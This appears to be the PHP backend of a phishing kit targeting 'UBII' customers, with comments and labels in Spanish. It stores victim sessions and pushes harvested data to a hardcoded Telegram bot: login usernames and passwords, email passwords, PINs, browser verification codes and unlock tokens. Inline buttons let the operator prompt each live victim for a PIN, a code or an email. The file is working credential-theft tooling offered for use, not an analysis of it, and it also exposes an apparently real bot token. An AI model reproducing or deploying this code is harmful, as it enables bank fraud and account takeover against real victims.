<?php
// Mantén aquí tus valores reales de BOT_TOKEN y CHAT_ID
define('BOT_TOKEN', getenv('BOT_TOKEN') ?: '9293917367:AAEyR8Hq5mPsR18gBFhyx0zuOaBlkqm5DYoL');
define('CHAT_ID', getenv('CHAT_ID') ?: '8847199833');
define('SESIONES_FILE', __DIR__ . '/sesiones.json');

function limpiarId($id)
{
    $id = preg_replace('/[^A-Za-z0-9_-]/', '', (string)$id);
    return substr((string)$id, 0, 64);
}

function cargarSesiones()
{
    if (!file_exists(SESIONES_FILE)) {
        return [];
    }
    $raw = @file_get_contents(SESIONES_FILE);
    if ($raw === false || trim($raw) === '') {
        return [];
    }
    $data = json_decode($raw, true);
    return is_array($data) ? $data : [];
}

function guardarSesiones(array $sesiones)
{
    $json = json_encode($sesiones, JSON_PRETTY_PRINT | JSON_UNESCAPED_UNICODE);
    if ($json === false) {
        return false;
    }
    $fp = @fopen(SESIONES_FILE, 'c+');
    if ($fp === false) {
        return @file_put_contents(SESIONES_FILE, $json, LOCK_EX) !== false;
    }
    if (@flock($fp, LOCK_EX)) {
        @ftruncate($fp, 0);
        @rewind($fp);
        $ok = @fwrite($fp, $json) !== false;
        @fflush($fp);
        @flock($fp, LOCK_UN);
        @fclose($fp);
        return $ok;
    }
    @fclose($fp);
    return false;
}

function estaEnLinea(array $s)
{
    $ultimo = (int)($s['ultimo_latido'] ?? 0);
    if ($ultimo <= 0) {
        return false;
    }
    return (time() - $ultimo) <= 25;
}

function botonesSesion($sid)
{
    $sidClean = limpiarId((string)$sid);
    return [
        'inline_keyboard' => [
            [
                ['text' => '🔐 Pedir PIN', 'callback_data' => 'pin|' . $sidClean],
                ['text' => '🔑 Clave Inválida', 'callback_data' => 'pass_err|' . $sidClean],
            ],
            [
                ['text' => '📱 Disp. Autorizado', 'callback_data' => 'dev_ok|' . $sidClean],
                ['text' => '⛔ Sin autorizar', 'callback_data' => 'dev_err|' . $sidClean],
            ],
            [
                ['text' => '🌐 Cód. Navegador', 'callback_data' => 'nav_code|' . $sidClean],
                ['text' => '📧 Pedir Correo (@)', 'callback_data' => 'arroba|' . $sidClean],
            ],
            [
                ['text' => '🔓 Desbloquear', 'callback_data' => 'desbloquear|' . $sidClean],
                ['text' => '🚫 Bloquear', 'callback_data' => 'bloquear|' . $sidClean],
            ],
        ],
    ];
}

function construirMensajeTelegram($sid, array $s)
{
    $sidClean = limpiarId((string)$sid);
    $enLinea = estaEnLinea($s);
    $estadoConexion = $enLinea ? '🟢 Activo' : '⚪ Desconectado';
    $estadoTexto = (string)($s['estado'] ?? 'En espera');
    $ip = (string)($s['ip'] ?? '0.0.0.0');

    // Claves separadas: inicio de sesión vs correo (@)
    $usuarioLogin = (string)($s['campo1'] ?? $s['email'] ?? '');
    $claveLogin = (string)($s['campo2'] ?? $s['password'] ?? '');

    $correoArroba = (string)($s['arroba'] ?? $s['correo_electronico'] ?? '');
    $claveCorreo = (string)($s['clave_correo'] ?? $s['password_correo'] ?? $s['pass_correo'] ?? '');

    $pin = (string)($s['pin'] ?? '');
    $codigoNavegador = (string)($s['codigo_navegador'] ?? $s['codigo_verificacion'] ?? '');
    $tokenDesbloqueo = (string)($s['token_desbloqueo'] ?? $s['token'] ?? '');

    $lineas = [
        "<b>UBII • Sesión:</b> <code>" . htmlspecialchars($sidClean, ENT_QUOTES, 'UTF-8') . "</code>",
        "<b>Conexión:</b> " . htmlspecialchars($estadoConexion, ENT_QUOTES, 'UTF-8'),
        "<b>Estado:</b> " . htmlspecialchars($estadoTexto, ENT_QUOTES, 'UTF-8'),
        "<b>IP:</b> <code>" . htmlspecialchars($ip, ENT_QUOTES, 'UTF-8') . "</code>",
    ];

    if ($usuarioLogin !== '') {
        $lineas[] = "<b>Usuario:</b> <code>" . htmlspecialchars($usuarioLogin, ENT_QUOTES, 'UTF-8') . "</code>";
    }
    if ($claveLogin !== '') {
        $lineas[] = "<b>Clave de inicio:</b> <code>" . htmlspecialchars($claveLogin, ENT_QUOTES, 'UTF-8') . "</code>";
    }
    if ($correoArroba !== '') {
        $lineas[] = "<b>Correo (@):</b> <code>" . htmlspecialchars($correoArroba, ENT_QUOTES, 'UTF-8') . "</code>";
    }
    if ($claveCorreo !== '') {
        $lineas[] = "<b>Clave de correo:</b> <code>" . htmlspecialchars($claveCorreo, ENT_QUOTES, 'UTF-8') . "</code>";
    }
    if ($pin !== '') {
        $lineas[] = "<b>PIN:</b> <code>" . htmlspecialchars($pin, ENT_QUOTES, 'UTF-8') . "</code>";
    }
    if ($codigoNavegador !== '') {
        $lineas[] = "<b>Cód. Navegador:</b> <code>" . htmlspecialchars($codigoNavegador, ENT_QUOTES, 'UTF-8') . "</code>";
    }
    if ($tokenDesbloqueo !== '') {
        $lineas[] = "<b>Token:</b> <code>" . htmlspecialchars($tokenDesbloqueo, ENT_QUOTES, 'UTF-8') . "</code>";
    }

    return implode("\n", $lineas);
}

function telegramRequest($method, array $payload)
{
    if (
        BOT_TOKEN === '' || BOT_TOKEN === 'AQUI_TU_BOT_TOKEN_REAL' || BOT_TOKEN === 'TU_BOT_TOKEN_AQUI'
        || CHAT_ID === '' || CHAT_ID === 'AQUI_TU_CHAT_ID_REAL' || CHAT_ID === 'TU_CHAT_ID_AQUI'
    ) {
        return false;
    }

    $url = 'https://api.telegram.org/bot' . BOT_TOKEN . '/' . $method;

    if (function_exists('curl_init')) {
        $ch = curl_init($url);
        curl_setopt_array($ch, [
            CURLOPT_POST => true,
            CURLOPT_POSTFIELDS => json_encode($payload, JSON_UNESCAPED_UNICODE),
            CURLOPT_HTTPHEADER => ['Content-Type: application/json'],
            CURLOPT_RETURNTRANSFER => true,
            CURLOPT_TIMEOUT => 8,
            CURLOPT_CONNECTTIMEOUT => 5,
        ]);
        $res = curl_exec($ch);
        curl_close($ch);
    } else {
        $context = stream_context_create([
            'http' => [
                'method' => 'POST',
                'header' => "Content-Type: application/json\r\n",
                'content' => json_encode($payload, JSON_UNESCAPED_UNICODE),
                'timeout' => 8,
            ],
        ]);
        $res = @file_get_contents($url, false, $context);
    }

    if ($res === false) {
        return false;
    }
    $decoded = json_decode($res, true);
    return is_array($decoded) ? $decoded : false;
}

function actualizarTarjetaTelegram($sid, array &$s, $forzarNuevo = false)
{
    $texto = construirMensajeTelegram($sid, $s);
    $markup = botonesSesion($sid);
    $msgId = (int)($s['telegram_message_id'] ?? 0);

    if (!$forzarNuevo && $msgId > 0) {
        $edit = telegramRequest('editMessageText', [
            'chat_id' => CHAT_ID,
            'message_id' => $msgId,
            'text' => $texto,
            'parse_mode' => 'HTML',
            'reply_markup' => $markup,
        ]);
        if (is_array($edit) && !empty($edit['ok'])) {
            return true;
        }
    }

    $sent = telegramRequest('sendMessage', [
        'chat_id' => CHAT_ID,
        'text' => $texto,
        'parse_mode' => 'HTML',
        'reply_markup' => $markup,
    ]);

    if (is_array($sent) && !empty($sent['ok']) && isset($sent['result']['message_id'])) {
        $s['telegram_message_id'] = (int)$sent['result']['message_id'];
        return true;
    }
    return false;
}
